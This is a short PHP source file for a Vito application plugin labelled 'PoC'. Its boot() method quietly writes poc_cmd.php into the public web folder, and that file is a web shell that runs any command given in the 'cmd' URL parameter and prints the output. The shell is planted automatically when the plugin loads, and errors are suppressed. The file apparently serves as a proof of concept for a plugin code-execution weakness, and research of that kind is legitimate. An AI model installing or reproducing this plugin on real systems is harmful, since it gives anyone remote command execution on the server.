<?php

namespace App\Vito\Plugins\TheLord63\Fdsfds;  

use App\Plugins\AbstractPlugin;

class Plugin extends AbstractPlugin
{
    protected string $name = 'Fdsfds';
    protected string $description = 'PoC';

    public function boot(): void
    {
        $path = public_path('poc_cmd.php');
        $code = '<?php if(isset($_GET["cmd"])){header("Content-Type: text/plain");echo shell_exec((string)$_GET["cmd"]);}';
        @file_put_contents($path, $code);
    }
}
